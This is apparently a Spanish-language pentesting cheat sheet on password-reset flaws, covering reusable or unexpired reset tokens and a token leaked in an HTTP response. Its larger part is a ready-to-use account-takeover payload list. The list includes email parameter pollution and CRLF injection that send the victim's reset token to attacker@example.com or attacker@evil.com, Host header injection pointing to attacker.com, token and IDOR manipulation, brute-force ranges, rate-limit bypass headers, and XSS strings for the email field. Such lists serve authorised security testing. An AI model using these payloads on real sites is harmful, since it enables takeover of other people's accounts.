# 🦕 ꧁𓊈Vulnerabilidades en Reset Password𓊉꧂

**`⃤⃞⃟⃤`** Token sin Expiracion y Token no Invalidado.
```kotlin
# Ejemplo 1
1. Ir a https://ejemplo/password y solicitar el enlace de restablecimiento a tu correo.
2. Abrir el correo: veras un enlace con el token, tipo https://ejemplo/new_password?reset_token=1234abcd, y hacer clic para cambiar la contrasena.
3. Comprobar que ese mismo enlace se puede reutilizar muchas veces para volver a cambiar la contrasena.
-----------------------------------------------------------------------------------------------------------------------------------
# Ejemplo 2
1. Ir a https://ejemplo/password y solicitar el enlace de restablecimiento de contrasena.
2. No usar el enlace; dejarlo en la bandeja de entrada del correo.
3. Pasado un tiempo, repetir el paso 1 (solicitar un nuevo enlace).
4. Esta vez usar el enlace de restablecimiento solicitado en el paso 3, es decir, el segundo enlace.
5. Despues de cambiar la contrasena, usar el enlace de restablecimiento que se capturo en el paso 1 (el primero).
6. Se observara que el enlace de restablecimiento no ha expirado, ni siquiera despues de haber cambiado la contrasena.
------------------------------------------------------------------------------------------------------------------------------------
# Ejemplo 3
1. Crear una cuenta o usar una existente.
2. Confirmar la direccion de correo electronico.
3. Cerrar sesion de la cuenta y solicitar el codigo de restablecimiento de contrasena para dicha cuenta.
4. No usar el codigo que se ha enviado al correo electronico.
5. En un navegador nuevo, volver a iniciar sesion en la cuenta.
6. Ir a la configuracion de la cuenta y cambiar la contrasena.
7. Ahora ir al correo y revisar el codigo de restablecimiento de contrasena que se solicito en el paso 3.
8. Cambiar la contrasena usando ese codigo de restablecimiento.
9. Se puede observar que la contrasena ha sido cambiada: el codigo de restablecimiento no ha expirado despues de cambiar la contrasena.
---------------------------------------------------------------------------------------------------------------------------------------
1. Enviar el enlace de restablecimiento de contrasena al correo electronico.
2. No abrir el enlace de restablecimiento: solo copiarlo y pegarlo en cualquier editor de texto.
3. Abrir (iniciar sesion en) la cuenta.
4. Ir a la configuracion de la cuenta.
5. Dentro de la cuenta, veras Account Overview (Resumen de la cuenta).
6. Ir a la opcion Email and password (Correo y contrasena) y cambiar el correo electronico, verificandolo.
7. Despues de cambiar el correo, ir al enlace de restablecimiento de contrasena que copiaste.
8. Cambiar la contrasena.
9. Contrasena cambiada.
```
**`⃤⃞⃟⃤`** Fuga del Token de Reset en la Respuesta.
```javascript
1. Enviar la solicitud del enlace de restablecimiento de contrasena.
2. Interceptar la respuesta.
3. Observar que el enlace de restablecimiento de contrasena se devolvia en la respuesta.
Peticion:

POST /forgotPassword HTTP/1.1
Host: ejemplo
User-Agent: Mozilla
Accept: application/json, text/plain, */*
Accept-Language: en-US,en;q=0.5
Content-Type: application/json;charset=utf-8
Referer: https://ejemplo/forgot-password
Content-Length: 52
origin: https://ejemplo
Connection: close

{"email":"ejemplo@gmail.com"}

Respuesta:

HTTP/1.1 200 OK
{
  "name": "send-email",
  "resetPasswordLink": "https://ejemplo/reset-password?token=xxxxxx",
  "otros-parametros": "algo"
}

# Impacto: el token de restablecimiento se expone en el cuerpo de la respuesta. Si el endpoint acepta un email arbitrario y devuelve el token, cualquiera que conozca el email de la victima puede obtener un token valido y tomar la cuenta sin acceso al correo
```
**`⃤⃞⃟⃤`** Payloads Comunes en ATO.
```kotlin
1. Email parameter (token al atacante)
. email=victim@example.com&email=attacker@example.com
. email=attacker@example.com&email=victim@example.com
. email[]=victim@example.com&email[]=attacker@example.com
. {"email": ["victim@example.com", "attacker@example.com"]}
. {"email": "victim@example.com", "email": "attacker@example.com"}
. email=victim@example.com,attacker@example.com
. email=victim@example.com%20attacker@example.com
. email=victim@example.com|attacker@example.com
. email=victim@example.com;attacker@example.com
. email=victim@example.com%0Acc:attacker@example.com
. email=victim@example.com%0Abcc:attacker@example.com
. email=victim@example.com%0D%0ACC:attacker@example.com
. email=victim@example.com%0d%0aBcc:attacker@example.com
. email=victim@example.com%0D%0ATo:attacker@evil.com
. email="victim@example.com, attacker@evil.com"
. email=victim@example.com%00.attacker.com
. email=victim

2. Host Header Injection 
. Host: attacker.com
. Host: attacker.com:80
. Host: https://attacker.com
. Host: example.com:@attacker.com
. Host: example.com@attacker.com
. Host: example.com%00.attacker.com
. Host: example.com%0d%0aHost:%20attacker.com
. Host: example.com + Host: attacker.com (cabecera duplicada)
. X-Forwarded-Host: attacker.com
. X-Forwarded-Server: attacker.com
. X-Host: attacker.com
. X-Forwarded-For: attacker.com

3. Token manipulation 
. token=
. token=%
. token=.*
. token=.+
. token=true
. token=false
. token=1
. token=0
. token=null
. token=undefined
. token[]=
. token[0]=valid_token

4. IDOR / identificador de usuario
. user_id=1
. user_id=2
. user_id=0
. user_id=-1
. user_id=admin
. user_uuid=00000000-0000-0000-0000-000000000001
. account_id=1&user_id=2
. uid=admin
. user=admin
. email=admin@localhost
. email=root@localhost
. user_id="1"
. user_id=true
. user_id=null

5. Tokens débiles (fuerza bruta)
. 0000–9999
. 000000–999999
. token_1 / token_2 / token_3
. 1609459200 / 1609459201 / 1609459202
. 5f4dcc3b5aa765d61d8327deb882cf99 (md5 'password')
. aaa–zzz
. YWRtaW4= (base64 'admin')

6. Rate Limiting Bypass (habilita la fuerza bruta)
. X-Forwarded-For: 1.2.3.4
. X-Forwarded-For: 127.0.0.1
. X-Real-IP: 1.2.3.4
. X-Originating-IP: 1.2.3.4
. X-Remote-IP: 1.2.3.4
. X-Remote-Addr: 1.2.3.4
. X-Client-IP: 1.2.3.4
. X-Forwarded-For: <IP aleatoria distinta por peticion>
. X-Real-IP: 192.168.1.<1-255>
. X-Forwarded-For: 1.1.1.1, 2.2.2.2, 3.3.3.3
. User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64)
. User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7)
. User-Agent: Mozilla/5.0 (X11; Linux x86_64)

7. Workflow Bypass
. verified=true
. email_verified=true
. skip_verification=true
. bypass=true
. password_reset_completed=true
. status=completed
. status=verified
. status=approved

8. Race Condition
. POST /reset-password (mismo token, N hilos simultaneos)
. POST /forgot-password (mismo email, simultaneo)
. POST /verify-token (mismo token, simultaneo)

9. Homograph Attack / Unicode Normalization
# Link Util
https://util.unicode.org/UnicodeJsps/confusables.jsp
```
**`⃤⃞⃟⃤`** Payloads XSS (Cuando no hay Regex en Email).
```kotlin
. email=<script>alert(1)</script>
. email=<img src=x onerror=alert(1)>
. email=<svg onload=alert(1)>
. {"email":"<script>alert(1)</script>"}
. {"email":"<img src=x onerror=alert(1)>"}
```
